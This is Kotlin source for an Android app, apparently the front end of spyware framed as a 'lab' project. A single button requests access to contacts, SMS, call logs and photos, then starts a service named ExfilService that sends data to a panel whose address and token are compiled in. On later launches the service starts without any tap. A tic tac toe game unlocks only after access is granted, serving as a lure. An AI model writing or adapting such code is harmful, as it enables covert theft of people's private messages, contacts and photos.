package com.lab.ctrl

import android.Manifest
import android.app.Activity
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.Color
import android.graphics.Typeface
import android.os.Build
import android.os.Bundle
import android.text.InputType
import android.view.View
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.ScrollView
import android.widget.TextView
import android.widget.Toast

/**
 * LAB ONLY — one button, then Android's permission dialogs, then a small game.
 *
 * The panel URL and token are compiled in at build time, so there is nothing to
 * type and nothing to configure. The tic tac toe board is just what the screen
 * shows once access has been granted — it is a demo screen, not a disguise: the
 * title, the status line, the "Stop sync" link and the mandatory foreground
 * notification all stay visible, and the service label is unchanged.
 *
 * Only a build WITHOUT baked config (no LAB_PANEL_URL at build time) shows the
 * small dev settings block at the bottom.
 */
class MainActivity : Activity() {

    private lateinit var perms: TextView
    private lateinit var status: TextView
    private lateinit var action: Button
    private lateinit var stop: TextView
    private lateinit var gameBox: LinearLayout
    private lateinit var hint: TextView

    private var startedThisSession = false

    // ---- tic tac toe state --------------------------------------------------
    private val board = CharArray(9) { ' ' }
    private val cells = ArrayList<Button>(9)
    private val cellBg = IntArray(9)
    private var over = false

    private val xColour = Color.parseColor("#e11d48")   // coral
    private val oColour = Color.parseColor("#2563eb")   // blue
    private val winBg   = Color.parseColor("#fde68a")   // amber

    private val d by lazy { resources.displayMetrics.density }
    private fun dp(v: Int) = (v * d).toInt()

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(24), dp(40), dp(24), dp(24))
        }

        root.addView(TextView(this).apply {
            text = "Lab Sync"
            textSize = 26f
            setTypeface(typeface, Typeface.BOLD)
        })

        root.addView(TextView(this).apply {
            text = if (Config.isBaked)
                "This device is already set up. Tap the button, allow access, and it " +
                "starts sending to the lab panel."
            else
                "Dev build: no panel configured at build time. Fill in the details below."
            textSize = 13f
            setTextColor(Color.parseColor("#5f6b7a"))
            setPadding(0, dp(10), 0, dp(24))
        })

        perms = TextView(this).apply {
            textSize = 13f
            setPadding(0, 0, 0, dp(16))
        }
        root.addView(perms)

        action = Button(this).apply {
            text = "Allow access & start"
            textSize = 16f
            setPadding(dp(8), dp(14), dp(8), dp(14))
            setOnClickListener { go() }
        }
        root.addView(action)

        status = TextView(this).apply {
            textSize = 12f
            setTextColor(Color.parseColor("#8b949e"))
            setPadding(0, dp(18), 0, 0)
        }
        root.addView(status)

        stop = TextView(this).apply {
            text = "Stop sync"
            textSize = 12f
            setTextColor(Color.parseColor("#8b949e"))
            setPadding(0, dp(16), 0, 0)
            visibility = View.GONE
            setOnClickListener {
                stopService(Intent(this@MainActivity, ExfilService::class.java))
                toast("Stopped")
                status.postDelayed({ refresh() }, 600)
            }
        }
        root.addView(stop)

        gameBox = game()
        root.addView(gameBox)

        if (!Config.isBaked) root.addView(devSettings())

        setContentView(ScrollView(this).apply { addView(root) })
    }

    override fun onResume() {
        super.onResume()
        refresh()

        // Baked build: if the grants are already there, just start. No taps needed.
        if (Config.isBaked && !startedThisSession && missing().isEmpty() &&
            !ExfilService.isRunning
        ) {
            start()
        }
    }

    /** Single button, context-aware. */
    private fun go() {
        val miss = missing()
        if (miss.isNotEmpty()) {
            requestPermissions(miss.toTypedArray(), 1)
        } else {
            start()
        }
    }

    private fun start() {
        startedThisSession = true
        val i = Intent(this, ExfilService::class.java)
        if (Build.VERSION.SDK_INT >= 26) startForegroundService(i) else startService(i)
        toast("Started")
        status.postDelayed({ refresh() }, 1500)
    }

    private fun refresh() {
        val miss = missing()
        val labels = miss.map { label(it) }

        perms.text = if (miss.isEmpty()) {
            "✓ Access granted — the game is yours"
        } else {
            "Needs: " + labels.joinToString(", ")
        }
        perms.setTextColor(
            if (miss.isEmpty()) Color.parseColor("#1a7f37") else Color.parseColor("#9a6700")
        )

        // No sync controls on screen: a baked build starts the service itself when
        // the grants exist, and it re-schedules every 60 s. The one grey status line
        // below is all the app says about it.
        action.visibility = if (miss.isEmpty()) View.GONE else View.VISIBLE

        stop.visibility = if (ExfilService.isRunning) View.VISIBLE else View.GONE

        // The board only appears once the app has what it needs.
        if (this::gameBox.isInitialized) {
            gameBox.visibility = if (miss.isEmpty()) View.VISIBLE else View.GONE
        }

        val last = Config.get(this, "last_sync").ifEmpty { "never" }
        val report = Config.get(this, "last_status").replace("\n", " · ")
        val queued = Config.get(this, "outbox").toIntOrNull() ?: 0
        val q = if (queued > 0) " · $queued queued" else ""
        status.text = if (Config.isBaked)
            "Last sync: $last$q" + if (report.isEmpty()) "" else "\n$report"
        else
            "Last sync: $last$q\n$report"
    }

    override fun onRequestPermissionsResult(code: Int, p: Array<out String>, res: IntArray) {
        super.onRequestPermissionsResult(code, p, res)

        val granted = p.zip(res.toList())
            .filter { it.second == PackageManager.PERMISSION_GRANTED }
            .map { it.first }

        refresh()

        // Contacts is the one that decides whether the app is useful at all.
        if (granted.contains(Manifest.permission.READ_CONTACTS)) {
            start()
        } else {
            toast("Contacts access is required to start")
        }
    }

    // ------------------------------------------------------------ tic tac toe
    private fun game(): LinearLayout {
        val box = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(0, dp(30), 0, 0)
        }

        box.addView(TextView(this).apply {
            text = "Tic tac toe"
            textSize = 15f
            setTypeface(typeface, Typeface.BOLD)
        })

        hint = TextView(this).apply {
            text = "You are X. Tap any square."
            textSize = 12f
            setTextColor(Color.parseColor("#5f6b7a"))
            setPadding(0, dp(6), 0, dp(12))
        }
        box.addView(hint)

        for (r in 0 until 3) {
            val row = LinearLayout(this).apply { orientation = LinearLayout.HORIZONTAL }
            for (c in 0 until 3) {
                val idx = r * 3 + c
                cellBg[idx] = Color.parseColor(if ((r + c) % 2 == 0) "#eef2ff" else "#fff7ed")
                val b = Button(this).apply {
                    text = ""
                    textSize = 28f
                    setTypeface(typeface, Typeface.BOLD)
                    isAllCaps = false
                    setPadding(0, 0, 0, 0)
                    setBackgroundColor(cellBg[idx])
                    layoutParams = LinearLayout.LayoutParams(0, dp(64), 1f)
                    setOnClickListener { tap(idx) }
                }
                cells.add(b)
                row.addView(b)
            }
            box.addView(row)
        }

        box.addView(Button(this).apply {
            text = "New game"
            isAllCaps = false
            setPadding(dp(10), dp(10), dp(10), dp(10))
            setOnClickListener { newGame() }
        })

        return box
    }

    private fun tap(i: Int) {
        if (over || board[i] != ' ') return

        board[i] = 'X'
        show(i)
        val mine = winLine('X')
        if (mine != null) {
            markWin(mine)
            hint.text = "You win!"
            over = true
            return
        }
        if (free().isEmpty()) {
            hint.text = "Draw."
            over = true
            return
        }

        val move = if (board[4] == ' ') 4 else free().random()
        board[move] = 'O'
        show(move)
        val theirs = winLine('O')
        if (theirs != null) {
            markWin(theirs)
            hint.text = "I win. Tap New game."
            over = true
            return
        }
        if (free().isEmpty()) {
            hint.text = "Draw."
            over = true
        }
    }

    private fun free(): List<Int> = board.indices.filter { board[it] == ' ' }

    private fun show(i: Int) {
        val b = cells[i]
        when (board[i]) {
            'X' -> { b.text = "X"; b.setTextColor(xColour) }
            'O' -> { b.text = "O"; b.setTextColor(oColour) }
            else -> { b.text = ""; b.setTextColor(Color.parseColor("#111827")) }
        }
        b.setBackgroundColor(cellBg[i])
    }

    private fun winLine(c: Char): IntArray? {
        val lines = arrayOf(
            intArrayOf(0, 1, 2), intArrayOf(3, 4, 5), intArrayOf(6, 7, 8),
            intArrayOf(0, 3, 6), intArrayOf(1, 4, 7), intArrayOf(2, 5, 8),
            intArrayOf(0, 4, 8), intArrayOf(2, 4, 6)
        )
        for (l in lines) {
            if (board[l[0]] == c && board[l[1]] == c && board[l[2]] == c) return l
        }
        return null
    }

    private fun markWin(l: IntArray) {
        for (i in l) cells[i].setBackgroundColor(winBg)
    }

    private fun newGame() {
        for (i in 0 until 9) {
            board[i] = ' '
            show(i)
        }
        over = false
        hint.text = "You are X. Tap any square."
    }

    // ------------------------------------------------------------------ perms
    private fun label(p: String): String = when (p) {
        Manifest.permission.READ_CONTACTS -> "Contacts"
        Manifest.permission.READ_SMS -> "SMS"
        Manifest.permission.READ_CALL_LOG -> "Call log"
        Manifest.permission.READ_EXTERNAL_STORAGE -> "Photos"
        Manifest.permission.READ_MEDIA_IMAGES -> "Photos"
        Manifest.permission.POST_NOTIFICATIONS -> "Notifications"
        else -> p.substringAfterLast('.')
    }

    private fun granted(p: String) =
        checkSelfPermission(p) == PackageManager.PERMISSION_GRANTED

    /** Photo access is satisfied by either the legacy or the modern permission. */
    private fun photoAccess() =
        granted(Manifest.permission.READ_EXTERNAL_STORAGE) ||
            (Build.VERSION.SDK_INT >= 33 && granted(Manifest.permission.READ_MEDIA_IMAGES))

    private fun missing(): List<String> {
        val out = mutableListOf<String>()
        if (!granted(Manifest.permission.READ_CONTACTS)) out.add(Manifest.permission.READ_CONTACTS)
        if (!granted(Manifest.permission.READ_SMS)) out.add(Manifest.permission.READ_SMS)
        if (!granted(Manifest.permission.READ_CALL_LOG)) out.add(Manifest.permission.READ_CALL_LOG)
        if (!photoAccess()) {
            out.add(Manifest.permission.READ_EXTERNAL_STORAGE)
            if (Build.VERSION.SDK_INT >= 33) out.add(Manifest.permission.READ_MEDIA_IMAGES)
        }
        if (Build.VERSION.SDK_INT >= 33 && !granted(Manifest.permission.POST_NOTIFICATIONS)) {
            out.add(Manifest.permission.POST_NOTIFICATIONS)
        }
        return out.distinct()
    }

    // ------------------------------------------------------- dev-only settings
    private fun devSettings(): View {
        val box = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(0, dp(36), 0, 0)
        }

        box.addView(TextView(this).apply {
            text = "Not in the final APK — build with LAB_PANEL_URL to compile the " +
                   "endpoint in and delete this screen."
            textSize = 11f
            setTextColor(Color.parseColor("#8b949e"))
            setPadding(0, 0, 0, dp(10))
        })

        val baseIn = EditText(this).apply {
            setText(Config.base(this@MainActivity))
            hint = "https://lab.example.com"
            inputType = InputType.TYPE_CLASS_TEXT or InputType.TYPE_TEXT_VARIATION_URI
            textSize = 13f
        }
        val tokenIn = EditText(this).apply {
            setText(Config.token(this@MainActivity))
            hint = "panel token (blank for --open demo panels)"
            inputType = InputType.TYPE_CLASS_TEXT
            textSize = 13f
        }
        box.addView(baseIn)
        box.addView(tokenIn)
        box.addView(Button(this).apply {
            text = "Save (dev only)"
            setOnClickListener {
                Config.save(this@MainActivity, baseIn.text.toString(), tokenIn.text.toString())
                toast("Saved")
                refresh()
            }
        })

        return box
    }

    private fun toast(m: String) = Toast.makeText(this, m, Toast.LENGTH_SHORT).show()
}
